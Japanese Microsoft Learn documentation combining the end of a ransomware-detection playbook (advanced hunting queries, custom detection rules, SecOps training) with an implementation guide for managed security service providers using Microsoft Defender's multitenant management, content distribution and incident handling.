[高度なハンティング](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-overview) は、クエリベースの脅威ハンティング ツールであり、ネットワーク内のイベントを探索して検査し、脅威インジケーターとエンティティを見つけることができます。 この柔軟でカスタマイズ可能な分析ツールは、既知の脅威と潜在的な脅威の両方に対して制約のない捜索を可能にします。 Microsoft Defenderはカスタムクエリを使って[カスタム検出ルール](https://learn.microsoft.com/ja-jp/defender-xdr/custom-detections-overview)を作成することもサポートしており、クエリが自動的に実行され、スケジュールされることに基づいてアラートが作成されます。

ランサムウェア アクティビティを事前にスキャンするには、ID、エンドポイント、アプリ、データに対して一般的に使用されるランサムウェア攻撃方法の高度なハンティング クエリのカタログを作成する必要があります。 すぐに使用できる高度なハンティング クエリの主要なソースを次に示します。

- [ランサムウェアの検索に関する](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-find-ransomware)記事
- 高度なハンティング クエリ用の GitHub リポジトリ:
    - [ランサムウェア固有の](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries/tree/master/Ransomware) クエリ
    - [クエリのすべてのカテゴリ](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries/tree/master/Ransomware)
- 脅威分析レポート
    - ランサムウェアの高度な攻撃手法: [広範かつ継続的な脅威](https://security.microsoft.com/threatanalytics3/05658b6c-dc62-496d-ad3c-c6a795a33c27/analystreport)に関するアナリスト レポート
    - 他のアナリスト レポートの高度な分析セクション

#### 自動ハンティング

高度なハンティング クエリを使用して、ランサムウェア攻撃方法の既知の要素 (通常とは異なる PowerShell コマンドの使用など) に基づいてカスタム検出ルールとアクションを作成することもできます。 カスタム検出ルールは、セキュリティ アナリストが確認および対処できるアラートを作成します。

カスタム検出ルールを作成するには、高度なハンティング クエリのページから [ **カスタム検出** ルールの作成] を選択します。 作成したら、次の項目を指定できます。

- カスタム検出ルールを実行する頻度
- ルールによって作成されたアラートの重大度
- 作成されたアラートの MITRE 攻撃フェーズ
- 影響を受けたエンティティ
- 影響を受けるエンティティに対して実行するアクション

### 焦点を絞ったランサムウェア検出のために SecOps チームを準備する

プロアクティブランサムウェア検出のために SecOps チームを準備するには、次のものが必要です。

- SecOps チームと組織向けの事前準備
- 必要に応じてセキュリティ アナリストトレーニング
- セキュリティ アナリストの最新の攻撃と検出エクスペリエンスを組み込むための継続的な運用作業

#### SecOps チームと組織向けの事前準備

SecOps チームと組織が、的を絞ったランサムウェア攻撃の防止に向けた準備を整えるために、次の手順を検討してください。

1. [ランサムウェア対策の迅速な展開 - フェーズ 3: 侵入を困難にする](https://learn.microsoft.com/ja-jp/security/ransomware/protect-against-ransomware-phase3) ガイダンスを使用して、ランサムウェアの防止に向けて IT およびクラウド インフラストラクチャを構成します。 このガイダンスのフェーズとタスクは、次の手順と並行して実行できます。
2. Defender for Endpoint、Defender for Office 365、Defender for Identity、Defender for Cloud Apps、アプリ ガバナンス アドオン、Defender for IoT、Microsoft Entra ID 保護 サービスの適切なライセンスを取得します。
3. 既知のランサムウェア攻撃方法または攻撃フェーズに合わせて調整された高度なハンティング クエリのカタログを作成します。
4. スケジュール、アラートの名前付け、自動アクションなど、既知のランサムウェア攻撃方法のアラートを作成する特定の高度なハンティング クエリのカスタム検出ルールのセットを作成します。
5. 大規模かつ組織的なランサムウェア攻撃の一部であることが判明しているインシデントを識別するために、必要に応じて新たに作成するための[カスタムタグ](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incidents)または標準のセットを決定する
6. ランサムウェア インシデントとアラート管理の運用タスクのセットを決定します。 例:
    - 階層 1 アナリストによる受信インシデントのスキャンと、調査のための階層 2 アナリストへのアラートと割り当てのプロセス。
    - 高度なハンティング クエリとそのスケジュールを手動で実行する (毎日、毎週、毎月)。
    - ランサムウェア攻撃の調査と軽減エクスペリエンスに基づく継続的な変更。

#### セキュリティ アナリストトレーニング

必要に応じて、セキュリティ アナリストに次の内部トレーニングを提供できます。

- 一般的なランサムウェア攻撃チェーン (MITRE 攻撃戦術と一般的な脅威手法とマルウェア)
- インシデントとアラートと、Microsoft Defender ポータルで次を使用してインシデントとアラートを検索して分析する方法:
    - Microsoft Defender XDRによって既に作成されたアラートとインシデント
    - Microsoft Defender ポータルの事前スキャンされた URL ベースのフィルター
    - インシデント API を使用したプログラムによる
- 使用する高度なハンティング クエリとその手動スケジュール (毎日、毎週、毎月)
- 使用するカスタム検出ルールとその設定
- カスタム インシデント タグ
- Microsoft Defender ポータルでの[ランサムウェア攻撃に関する最新の脅威分析レポート](https://security.microsoft.com/threatanalytics3?page_size=30&amp;filters=tags%3DRansomware&amp;ordering=-lastUpdatedOn&amp;fields=displayName,alertsCount,impactedEntities,reportType,createdOn,lastUpdatedOn,tags,flag)

#### 運用学習と新しい脅威に基づく継続的な作業

SecOps チームの継続的なツールとプロセスのベスト プラクティスとセキュリティ アナリストのエクスペリエンスの一部として、次の操作を行う必要があります。

- 次を使用して、高度なハンティング クエリのカタログを更新します。
    - Microsoft Defender ポータルまたは [Advanced Hunting GitHub リポジトリ](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries/tree/master/Ransomware)の最新の脅威分析レポートに基づく新しいクエリ。
    - 脅威の識別またはアラート品質の向上のために最適化するために、既存のものに対する変更。
- 新しいまたは変更された高度なハンティング クエリに基づいて、カスタム検出ルールを更新します。
- ランサムウェア検出の運用タスクのセットを更新します。

ヒント

さらに詳しく知りたいですか？ Tech Community 内の Microsoft Security コミュニティにご参加ください: 「[Microsoft Defender XDR Tech Community](https://techcommunity.microsoft.com/t5/microsoft-365-defender/bd-p/MicrosoftThreatProtection)」。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/playbook-managed-security"} -->
## マネージド セキュリティ サービス プロバイダー (MSSP) 向け Microsoft Defender ポータル実装ガイド - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/playbook-managed-security
- Summary: マルチテナント管理機能を備えたMicrosoft Defender ポータルを実装するパートナーおよび SOC アーキテクト向けの実装ガイド。

Microsoft Defender ポータルは、複数の顧客テナント間でインシデント管理、脅威ハンティング、ワークロード管理を統合した統合セキュリティ運用プラットフォームです。 これらの機能とその利点の包括的な概要については、「[マルチテナント管理Microsoft Defender](https://learn.microsoft.com/ja-jp/defender-xdr/mto-overview)」を参照してください。

このガイドでは、マネージド セキュリティ サービス プロバイダー (MSSP) のテナント管理の実装に焦点を当てます。 初期セットアップと顧客オンボードから、MSSP の高度な運用ワークフローまでのプロセス全体について説明します。

#### 差別化要因 & 主な機能

MSSP 用のMicrosoft Defender ポータルの主な機能は次のとおりです。

- **統合インシデント管理**: 1 つの統合インシデント キューには、Microsoft Sentinel、Microsoft Defender、およびサード パーティのソースからのデータが含まれます。 詳細については、「テナント間でのセキュリティ操作の管理」を参照してください。
- **クロスプラットフォームの脅威ハンティング**: セキュリティ データ全体にわたる統合されたハンティング機能により、ポータルを切り替える必要がなくなり、アナリストは顧客ベース全体で必要なデータを簡単に見つけることができます。 詳細については、「 高度なハンティング」を参照してください。
- **プロアクティブな攻撃の中断**: 攻撃の中断は、進行中の攻撃を停止することでプロアクティブな保護を提供します。 これは、ネイティブ Microsoft Defender テクノロジと、SAP、[AWS](https://learn.microsoft.com/ja-jp/azure/sentinel/aws-disruption)、Proofpoint、Okta などのサード パーティの環境全体で機能します。 Microsoft Defenderは、侵害された資格情報を自動的に取り消し、悪意のあるセッションを分離し、攻撃者の足掛かりを中和することで、ドウェル時間を短縮し、横移動を防ぎます。
- **攻撃パスの分析と露出の視覚化**: サイバー攻撃者が脆弱性を悪用して顧客の環境で公開された資産間を横方向に移動する方法を視覚化することで、攻撃パスを分析し、露出を減らします。 露出の削減に関するガイド付き推奨事項を取得し、各公開の潜在的な影響に基づいてアクションに優先順位を付けます。 詳細については、「Microsoft セキュリティ露出管理」を参照してください。
- **検出精度の向上**: Microsoft Defender信号の深さと、Microsoft Sentinelからのログ ソースの柔軟性を組み合わせることで、迅速かつ正確に検出および調査できます。 その結果、シグナル対ノイズ比が向上し、アラートの相関関係が強化されます。
- **AI を利用したセキュリティ操作**: インシデントの概要とレポート、ガイド付き調査、自動生成されたMicrosoft Teams メッセージ、コード分析などにMicrosoft Security Copilotを活用します。 詳細については、「 エージェント AI の概要」を参照してください。
- **スケーラブルなマルチテナント管理**: テナントのアラート、インシデント、資産の集計ビューを取得し、すべてのテナントのデータを検索し、カスタム検出ルール、エンドポイント セキュリティ ポリシー、分析ルール、自動化ルールなどの コンテンツ管理と配布機能 を使用して、テナント全体で一貫したセキュリティ ベースラインを維持します。
- **継続的な改善分析情報**: 類似のサイバー攻撃や繰り返しのサイバー攻撃を防ぐための、インシデント後のカスタマイズされた推奨事項を受け取ります。これは、アクションが完了すると自動的に準備スコアを改善するために、Microsoft セキュリティ露出管理イニシアチブに直接結び付けられます。

Microsoft Defender ポータルでセキュリティ操作を構築するには、前提条件を読み、次の手順に従います。

1. 手順 1 - 環境を準備する: MSSP 環境を準備し、マルチテナント構成に顧客をオンボードする
2. 手順 2 - コンテンツ管理: セキュリティ コンテンツを 1 回ビルドし、すべての顧客テナントに効率的にデプロイします。
3. 手順 3 - マルチテナント セキュリティ運用: 顧客テナント全体で、毎日のインシデント対応、脅威ハンティング、調査を実行します。

### 前提条件

顧客をMicrosoft Defender ポータルに移行するには、Microsoft Sentinel ワークスペースを移行し、セキュリティ操作の継続性を確保する必要があります。

- 技術的な移行プロセスについては、「[Microsoft SentinelをMicrosoft Defender XDRに接続](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-sentinel-onboard)する」を参照してください。
- 移行を開始する前に、顧客との明確なタイムラインと期待を確立する
- マルチテナント アクセス要件を確認し、顧客テナントごとに適切な委任が構成されていることを確認します
- 各顧客の環境とコンプライアンス要件に基づいて、最適なワークスペース構成 (プライマリとセカンダリ) を決定する

### 手順 1 - 環境を準備する

#### 複数の顧客テナントへのアクセスを設定する

MSP は、複数の方法で顧客テナントへのアクセスを委任できます。 [委任アクセスのオプションの詳細をご確認ください](https://learn.microsoft.com/ja-jp/partner-center/customers/gdap-introduction)。そうすることで、組織のニーズと顧客の要件に最も適したアプローチを選択できます。

Note

MSSP でワークスペース間ルールを使用しないシナリオがあります。 たとえば、複数の個々のワークスペースに同じルールが適用される場合、データを相互に関連付ける必要はありません。 このシナリオでは、MSP は適用対象のワークスペースに同じルールをプッシュする必要があります。

##### 高度な自動化ルール/プレイブック シナリオ

オートメーション ルールとプレイブックを使用する高度なシナリオの中には、引き続き Azure Lighthouse の使用が必要な場合があります。 たとえば、プレイブックが顧客テナントでアクションを実行する必要がある場合に、パートナー テナントでホストされているプレイブックの知的財産を保護します。 もう 1 つの例については、「[自動化ルールを使用したMicrosoft Sentinelでの脅威対応の自動化](https://learn.microsoft.com/ja-jp/azure/sentinel/automate-incident-handling-with-automation-rules?tabs=onboarded#permissions-in-a-multitenant-architecture)」を参照してください。

##### 統合RBAC

Office 365顧客のMicrosoft Defenderを管理する際に統合 RBAC を使用する場合は、Defender for Office 365 Plan 2 ライセンスが必要です。 詳細については、以下を参照してください:

- [メールとコラボレーションのアクセス許可の対応付け](https://learn.microsoft.com/ja-jp/defender-xdr/compare-rbac-roles#email--collaboration-permissions-mapping)
- [Exchange Online のアクセス許可マッピング](https://learn.microsoft.com/ja-jp/defender-xdr/compare-rbac-roles#exchange-online-permissions-mapping)

##### Azure B2B

Azure B2B の招待ゲストは、以前は Microsoft Exchange Online RBAC の対象だったエクスペリエンスではサポートされません。 Defender for Office 365統合 RBAC はExchange Online 管理 API に依存するため、Defender for Office 365で実行されるアクションには制限があります。 B2B ゲスト管理者は、次のような特定のアクションを実行しようとしたときにエラーが発生する可能性があります。

- 隔離期間中のメールメッセージの公開。

#### エンタイトルメントを管理する

[エンタイトルメント管理](https://learn.microsoft.com/ja-jp/entra/id-governance/entitlement-management-overview) は [、アクセス](https://learn.microsoft.com/ja-jp/entra/id-governance/identity-governance-overview) 要求ワークフロー、アクセス割り当て、レビュー、有効期限を自動化することで、組織が ID とアクセス ライフサイクルを大規模に管理できるようにする ID ガバナンス機能です。

一般的なエンタイトルメント管理の構成は次のとおりです。

- B2B Collaboration

    - 外部ユーザーをゲストとしてテナントに招待する
    - 条件付きアクセス、MFA、ライフサイクル管理をサポート
    - 管理できるアプリ/リソース アクセスを必要とするパートナー、サプライヤー、請負業者に最適
- テナント間アクセス設定

    - 受信/送信コラボレーションに対するきめ細かい制御
    - テナント間で MFA とデバイスコンプライアンスの要求を信頼する
    - 既定またはorganization固有のポリシーを構成する
- B2B 直接接続

    - 2 つのMicrosoft Entra テナント間の相互信頼を有効にします
    - ゲストを追加せずに Teams 共有チャネルを介したシームレスなコラボレーション
    - ユーザーが自宅の資格情報を保持する継続的なパートナーシップに最適

多くの場合、MSSP の最も関連性の高い選択肢は、B2B Collaborationとテナント間のアクセス設定の組み合わせです。

この図は、顧客テナント内での B2B コラボレーション ゲストの表示を示しています。

[Image: B2B コラボレーションを示す図。]

各 SOC ロールのロール割り当ての例については、[Microsoft Sentinel 組み込みロールから Microsoft Defender 統合 RBAC ロールへのアクセス許可マッピングの例](https://learn.microsoft.com/ja-jp/defender-xdr/compare-rbac-roles)を参照してください。

### 手順 2 - コンテンツを管理する

#### コンテンツの管理と配布

Microsoft Sentinelでは、コンテンツはセキュリティ操作を有効にする構成要素を指します。 これには、分析ルール、データ コネクタ、ハンティング クエリ、パーサー、プレイブック、ウォッチリスト、ワークブックが含まれます。 [Microsoft Sentinel には、](https://learn.microsoft.com/ja-jp/azure/sentinel/sentinel-solutions)そのまま利用することも、カスタマイズすることもできる組み込みコンテンツが用意されています。 また、特定の要件を満たすためにカスタム コンテンツを作成して配布することもできます。 効果的なコンテンツ管理と配布により、一貫性のあるセキュリティ ベースライン、迅速な脅威対応、および顧客テナント全体のスケーラブルな運用が保証されます。

Microsoft Defender ポータルで動作する MSP には、大規模なセキュリティ コンテンツを管理および配布するためのいくつかのツールがあります。

| **オプション** | **最適な用途** | **技術的な詳細** | **主な機能** | **詳細情報** |
| --- | --- | --- | --- | --- |
| **ネイティブマルチテナント コンテンツ配布** | 多くのテナントにわたる標準コンテンツの迅速な展開 | Defender ポータルの組み込みのマルチテナント管理を使用します。 OOB コンテンツまたは軽くカスタマイズされたコンテンツに最適です。 | - 1 回作成し、複数のテナントにまたがるすべての場所にデプロイする<br>- ターゲット スコープ (デバイス、ワークスペース) でコンテンツを実行する<br>- 重複とエラーを減らすための一元的な追跡 | [マルチテナント管理でのコンテンツ配布](https://learn.microsoft.com/ja-jp/defender-xdr/mto-distribution-profiles) |
| **Microsoft Sentinel リポジトリ (コードとしてのコンテンツ)** | 構造化 DevOps プロセスと中程度のカスタマイズニーズ | 高度なガバナンスとライフサイクル管理を有効にします。 人的エラーの迅速な構成と削減。 | - 自動化を使用して SIEM コンテンツを管理する<br>- バージョン管理、テスト、デプロイに CI/CD プラクティスを適用する<br>- ネイティブ分散と DevOps を組み合わせたハイブリッド ワークフローをサポート | [Microsoft Sentinel リポジトリを使用してコンテンツをコードとして管理する (パブリック プレビュー)](https://aka.ms/microsoft-sentinel-repos) |
| **カスタム CI/CD パイプライン** | テナント間でのカスタマイズと自動化の最大化 | Azure DevOps またはGitHub Actionsを使用してビルドされます。 カスタム スクリプトと構成ファイルが必要です。 高度なコンテンツ タイプの現在のメソッド。 | - 複雑なワークフローに対する完全な柔軟性<br>- カスタム テストと統合 | [リポジトリのデプロイをカスタマイズする (パブリック プレビュー)](https://learn.microsoft.com/ja-jp/azure/sentinel/ci-cd-custom-deploy) |

Tip

ハイブリッド アプローチをお勧めします。即時展開のニーズに対応するネイティブマルチテナント管理コンテンツ配布機能と、カスタム コンテンツ開発、テスト、高度な自動化シナリオ用の CI/CD ワークフローを組み合わせることをお勧めします。

#### MSSP の一般的なリポジトリ アーキテクチャ パターン

複数顧客の CI/CD パイプラインに関する重要な考慮事項は、すべてのクライアントにサービスを提供するための最適な構造を選択することです。 ユニバーサル アプローチはありませんが、次の 3 つのパターンを考慮することをお勧めします。

##### パターン 1: 汎用コンテンツの中央リポジトリ、カスタマイズされたコンテンツ用の顧客固有のリポジトリ

- すべての顧客にデプロイされる共通コンテンツ用の 1 つの中央リポジトリ
- 顧客固有のカスタマイズ用の個々のリポジトリ
- 各顧客ワークスペースは両方のリポジトリに接続します
- バランスの取れた共通コンテンツとカスタマイズされたコンテンツニーズを持つ MSP に最適

    [Image: 中央および顧客固有のコンテンツのデプロイを示すリポジトリ アーキテクチャ]

##### パターン 2: カスタム フォルダーを含む単一リポジトリ

- 1 つのリポジトリ内のすべてのコンテンツ
- 共有データ ソースに基づくフォルダー構造 (Entra ID Analytics など) や顧客名
- 顧客接続ごとにカスタマイズされたデプロイ パイプライン
- より多くの初期セットアップが必要ですが、リポジトリ管理が簡素化されます

    [Image: カスタム フォルダーデプロイ ワークフローを使用した単一リポジトリ アーキテクチャ]

##### パターン 3: 顧客ごとに 1 つのリポジトリ

- 顧客間での完全なコンテンツ分離
- 顧客ごとの完全なカスタマイズの柔軟性
- 固有のコンテンツ要件をお持ちのお客様に最適
- 管理オーバーヘッドは高いが、最大限の分離を実現

    [Image: 顧客テナントごとの個々のリポジトリ アーキテクチャ]

CI/CD パイプラインをカスタマイズするには、各リポジトリ ブランチの構成ファイルを使用して優先度の高いコンテンツのデプロイに優先順位を付け、デプロイしないコンテンツを除外し、パラメーター ファイルを対応するコンテンツ ファイルにマップします。 詳細については、「 [接続構成をカスタマイズする](https://learn.microsoft.com/ja-jp/azure/sentinel/ci-cd-custom-deploy#customize-your-connection-configuration)」を参照してください。

マルチテナント シナリオで Azure DevOps を使用する方法の詳細については、「[Azure DevOps を使用して MSSP とマルチテナント環境のMicrosoft Sentinelを管理する」を](https://techcommunity.microsoft.com/blog/microsoftsentinelblog/use-azure-devops-to-manage-sentinel-for-mssps-and-multi-tenant-environments/4008109)参照してください。

#### 共有コンテンツ管理に関する考慮事項

MSSP と顧客の両方がコンテンツを管理すると、特にコンテンツ管理にコードとしてのコンテンツとポータルの両方を使用している場合に、競合が発生する可能性があります。 コードとしてのコンテンツ リポジトリのUpdatesは、ポータルを介してそのコンテンツに加えられた変更を上書きします。

このような競合を防ぐには、次のことをお勧めします。

- 一元管理のみ - MSSP ユーザーのみがコンテンツを作成および更新できるようにアクセス許可を制限します。
- クリア マーカーを使用した共有管理 - MSSP で管理される項目に名前付け規則のプレフィックスを付けます。 これにより、ローカル更新が可能になりますが、エラーは減ります。

### 手順 3 - マルチテナント セキュリティ操作

#### テナント間でセキュリティ操作を管理する

Microsoft Defender ポータルでは、関連するすべての情報が提供されるため、別のポータルやページに切り替える必要はありません。 統合されたインシデント キューと、イベントとアラートを関連付ける機能により、より大規模で包括的な攻撃が発生する可能性があり、完全な攻撃ストーリーが提供されます。 また、検出元と製品名を表示したり、フィルターを適用して共有したりできるため、インシデントとアラートのトリアージがより効率的になります。

##### インシデントとアラートを管理する

- **インシデントトリアージ:** トリアージ インシデントは、Defender ポータルの [調査と対応] セクションから始まる、SOC のコア アクティビティです。 Defender と連携した Microsoft Sentinel のインシデントとアラートの統合により、関連情報をすべて 1 か所に集約できるため、ポータルやページを切り替えて確認する必要がなくなります。 この合理化されたワークフローでは、一部のアナリストが既存の SOC プロセスの再トレーニングと更新を必要とする場合があります。

    詳細については、「 [Defender ポータルのインシデントトリアージ プロセスを更新する」を](https://learn.microsoft.com/ja-jp/azure/sentinel/move-to-defender#update-incident-triage-processes-for-the-defender-portal)参照してください。
- **アラートの関連付けとインシデントのマージ:** Defender の相関エンジンは、個別のインシデント内のアラート間の一般的な要素を認識すると、インシデントをマージします。 新しいアラートが [相関](https://learn.microsoft.com/ja-jp/defender-xdr/alerts-incidents-correlation#incident-creation-and-alert-correlation) 条件を満たすと、Defender は、すべての検出ソースから新しいインシデントに関連する他のアラートと集計して関連付けます。 統合インシデント キューは、より包括的な攻撃を明らかにし、アナリストの効率を高め、完全な攻撃ストーリーを提供します。

    [複数ワークスペースの](https://learn.microsoft.com/ja-jp/azure/sentinel/workspaces-defender-portal#primary-and-secondary-workspaces)シナリオでは、プライマリ ワークスペースからのアラートのみがMicrosoft Defenderデータと関連付けられます。 インシデントをマージできないシナリオもあります。

    詳細については、「 [Defender ポータルでのアラートの関連付けとインシデントのマージ方法について」を](https://learn.microsoft.com/ja-jp/azure/sentinel/move-to-defender#understand-how-alerts-are-correlated-and-incidents-are-merged-in-the-defender-portal)参照してください。
- **マルチテナント organization:** 統合キュー内の顧客テナント全体でインシデント、アラート、ケースを表示および管理できます。 各アナリストは、管理しているテナントでマルチテナント ビューを設定できます。 詳細については、「 [Microsoft Defender マルチテナント管理](https://learn.microsoft.com/ja-jp/defender-xdr/mto-overview)」を参照してください。
- **外部チケット システムとの統合:** 外部チケット システムが、管理するアラートとインシデントをフェッチして同期する場合は、 [Microsoft Graph REST API v1.0](https://learn.microsoft.com/ja-jp/graph/api/resources/security-api-overview) を使用して、さまざまなシステム間でインシデントとアラートをシームレスに統合し、効率的に管理することをお勧めします。

    Microsoft Sentinel SecurityInsights API を使用してMicrosoft Sentinel インシデントと対話する場合は、応答本文の変更により、自動化条件を更新し、条件をトリガーすることが必要になる場合があります。

    詳細については、「 [API の構成」を](https://learn.microsoft.com/ja-jp/azure/sentinel/move-to-defender#configure-apis)参照してください。

##### 高度な狩猟

高度なハンティングを使用すると、複数のテナントとワークスペース間の電子メール、データ、デバイス、アカウントの侵入試行と侵害アクティビティを 1 か所で同時に事前に検索できます。 Microsoft Defender ポータル (MTO) にオンボードされた Microsoft Sentinel ワークスペースを持つ複数のテナントがある場合、クエリ内で workspace 演算子を使用することで、すべてのワークスペースのデータを対象に、複数のワークスペースおよびテナントにまたがって Microsoft Sentinel でクエリを実行できます。

詳細については、「[Microsoft Defender マルチテナント管理での高度な追求](https://learn.microsoft.com/ja-jp/defender-xdr/mto-advanced-hunting)」を参照してください。

#### テナント間でワークロードを管理する

このセクションでは、MTO またはその他の利用可能な手段を使用して、特定のワークロードを管理するために使用できるさまざまなアクションと方法について説明します。

##### Endpoints

Defender ポータルのマルチテナント ビューでは、セキュリティ管理者は、ポータルを切り替える必要なく、すべてのテナントのポリシーを含む、organization全体のすべてのセキュリティ ポリシーの統合ビューを提供します。 このページにアクセスするには、 **Endpoints**&gt;**Configuration Management**&gt;**Endpoint セキュリティ ポリシー**にアクセスします。

テナントが Defender (MTO) のマルチテナント管理にオンボードされると、オンボードされているすべてのテナントのエンドポイントを [**\[デバイス**](https://mto.security.microsoft.com/machines) ] ページで管理できます。 詳細については、「 [マルチテナント管理のデバイス](https://learn.microsoft.com/ja-jp/defender-xdr/mto-tenant-devices)」を参照してください。

Important

Defender ポータルのマルチテナント ビューで複数のテナントのセキュリティ設定を管理するには、次の RBAC 要件を含め、テナントごとに 1 つのテナントのセキュリティ設定を構成するために、すべての前提条件に従う必要があります。

- Microsoft Defenderの場合は、セキュリティ管理者ロール (またはセキュリティ構成管理アクセス許可をすべてのデバイスにスコープ指定したカスタム ロール) を使用します。
- Microsoft Intuneの場合は、エンドポイント セキュリティ マネージャーロールを使用します
- 各 Defender テナント内のデバイスは、対応するMicrosoft Entra テナントに関連付ける必要があります

詳細については、「[Intuneを使用して、Intuneに登録されていないデバイスのMicrosoft Defender設定を管理する」を](https://learn.microsoft.com/ja-jp/mem/intune/protect/mde-security-integration)参照してください。

Note

Defender (MTO) のマルチテナント管理では、Microsoft Defender for Businessテナントはサポートされていません。

##### Emailとコラボレーション ツール

顧客テナントでメールやコラボレーションのワークロードを管理する場合、利用可能な機能はMicrosoft Entra B2Bを使うか、細かい権限委譲管理者権限(GDAP)を使うかによって異なります。

Note

- **Microsoft Entra B2B**:招待ゲストは、Exchange Onlineの役割ベースアクセス制御(RBAC)に依存するMicrosoft Defender for Office 365のアクションで制限に直面する可能性があります。 例としては、Azure B2Bを参照してください。
- **GDAP:**アクセスは、GDAP関係で設定されたワークロードおよびMicrosoft Entraの役割に依存します。 [GDAP でサポートされるワークロード](https://learn.microsoft.com/ja-jp/partner-center/customers/gdap-supported-workloads)と[GDAP のロール ガイダンス](https://learn.microsoft.com/ja-jp/partner-center/customers/gdap-least-privileged-roles-by-task)を確認してください。

##### アイデンティティーズ

Defender ポータルのマルチテナント ビューを使用すると、複雑な組織は、それらのテナント データへのアクセスを失うことなく、リージョンとビジネス ユニットを個々のテナントに分離する手段を提供します。

テナントが Defender (MTO) のマルチテナント管理にオンボードされると、オンボードされているすべてのテナントの ID を [ID] ページで管理できます。 詳細については、「 [マルチテナント ID」を](https://learn.microsoft.com/ja-jp/defender-xdr/multitenant-identities-inventory)参照してください。

##### クラウド アプリケーション

**Microsoft Defender for Cloud Apps**は、関連するライセンスと、ライセンスがプロビジョニングされているテナントのコンプライアンス境界に付属するサービスとしてのソフトウェア (SaaS) セキュリティ ソリューションです。 このアーキテクチャにより、Microsoft 365 および Azure コネクタのみがアクティビティを取り込み、それらのテナント内のユーザーに対してアラートをトリガーします。 ただし、複数のサード パーティ製コネクタを接続することはできます。

Defender for Cloud Appsは、Microsoft Defenderとネイティブに統合され、同じマルチテナント機能に従います。 コネクタは特定のテナントに制限されていますが、 `CloudAppEvents` テーブル内の各テナントから取り込まれたデータと、インシデントまたはアラートは MTO を介して使用できます。 テナント間やトリアージ インシデント、またはDefender for Cloud Appsシグナルから発生するイベントを検索できます。

詳細については、「[Microsoft Defender for Cloud Apps の概要](https://learn.microsoft.com/ja-jp/defender-cloud-apps/what-is-defender-for-cloud-apps)」を参照してください。

##### 雲

**Microsoft Defender for Cloud** は、Microsoft Defenderと統合されています。 この統合により、Defender ポータル内で Defender for Cloud のアラートとインシデントにアクセスでき、クラウド リソース、デバイス、ID にまたがる調査に関するより豊富なコンテキストが提供されます。 これにより、セキュリティ チームは、クラウド環境で発生する疑わしいイベントや悪意のあるイベントなど、攻撃の全体像を把握できます。

詳細については、「 [Microsoft Defender for Cloud とは」](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/defender-for-cloud-introduction)を参照してください。

##### 露出管理

**Microsoft Security Exposure Management** は、会社の資産とワークロード全体のセキュリティ体制の統一されたビューを提供するセキュリティ ソリューションです。 これにより、セキュリティ コンテキストを使用して資産情報が強化され、攻撃対象の表面を事前に管理し、重要な資産を保護し、露出リスクを調査して軽減するのに役立ちます。

詳細については、「[Microsoft セキュリティ露出管理とは」](https://learn.microsoft.com/ja-jp/security-exposure-management/microsoft-security-exposure-management)を参照してください。

##### データ

**Microsoft Purview** データ セキュリティ ソリューションは、クラウド、SaaS、オンプレミスのデータ ストア間で統合されたデータ検出、分類、保護を提供します。 これらは、データ リスクを実用的なセキュリティシグナルに変えることで、Defender とMicrosoft Sentinelを補完し、機密データが存在する場所、アクセスまたは共有される方法を理解するのに役立ちます。 詳細については、「 [Microsoft Purview データ セキュリティ ソリューション](https://learn.microsoft.com/ja-jp/purview/purview-security)」を参照してください。

主な統合は次のとおりです。

- **アラートとインシデント (Defender とSentinel):** Microsoft Purview データ損失防止、Insider Risk Management と秘密度ラベルベースの検出により、統合インシデント キューに流れ込むアラートが生成されます。 これにより、デバイス、ID、クラウド アプリケーション、およびネットワーク信号との相関関係、クロスドメイン攻撃ストーリーの表示、アナリストのコンテキスト切り替えの削減が可能になります。 Microsoft Purview アラートがインシデントの一部である場合、統合ポータルにはメタデータが表示され、他の Defender アラートやSentinelアラートと同様に、Microsoft Graph セキュリティ API を介して自動化ルールやプレイブックで使用できます。
- **ハンティングと調査 (高度なハンティング):** データ損失防止 (DLP) ヒット、ファイル アクセスの異常、ラベルの変更などの Microsoft Purview イベントは、Defender の高度なハンティング スキーマで使用できます。 MTO ポータルでテナント間クエリを実行して、データ、ID、エンドポイントのシグナルにまたがるパターンを検索できます。 たとえば、1 人のユーザーから高い感度のファイルダウンロードが急増し、その後に異常なサインイン動作が続きます。
- **コンテキスト エンリッチメント:**Purview のデータ インベントリと分類は、重要なデータ資産を露出分析情報と攻撃パスにマッピングすることで、セキュリティ露出管理ストーリーを強化します。 これにより、公開されたデータのビジネスへの影響に基づいて軽減策の優先順位を付けるのに役立ちます。

#### ケースの管理

統合セキュリティ運用ポータルは、外部チケット システムへの依存を排除し、Defender ポータル内でセキュリティ コンテキストを維持するためのネイティブ ケース管理を提供します。 ケース機能、ワークフロー、インシデントと IoC のリンク、RBAC 要件、カスタマイズ オプションに関する完全なガイダンスについては、「 [ケースの概要](https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-case-management)」を参照してください。 マルチテナント ケース管理については、「 [MTO でケースを管理](https://learn.microsoft.com/ja-jp/defender-xdr/mto-manage-cases)する」を参照してください。

Note

ケースマネジメントはカスタムワークフロー、タスク割り当て、豊富なコラボレーション、証拠リンクをサポートします。

#### Microsoft Sentinel data lake の使用を開始する

[Microsoft Sentinel](https://learn.microsoft.com/ja-jp/azure/sentinel)には、コストの最適化、データ管理の簡素化、セキュリティ運用での AI の導入の促進に役立つ、統合されたセキュリティ [データ レイク](https://learn.microsoft.com/ja-jp/azure/sentinel/datalake/sentinel-lake-overview)が含まれています。 このデータ レイクは、Microsoft Sentinel プラットフォームの基盤として機能します。 クラウドネイティブのアーキテクチャを備え、すべてのセキュリティ データをまとめ、可視性の向上、より深いセキュリティ分析、コンテキスト認識を実現します。 手頃な価格で長期的なリテンション期間を提供し、組織はコストを損なうことなく堅牢なセキュリティを維持できます。

Microsoft Sentinel プラットフォームを使用すると、プロフェッショナル サービス、マネージド サービス、エージェント ソリューションを通じて MSSP オファリングを拡張できます。

- デプロイ、構成、コストの最適化において価値の高い機会を得て、レイク アーキテクチャに関するアドバイザリ、コンサルティング、戦略的なガイダンスを提供します。
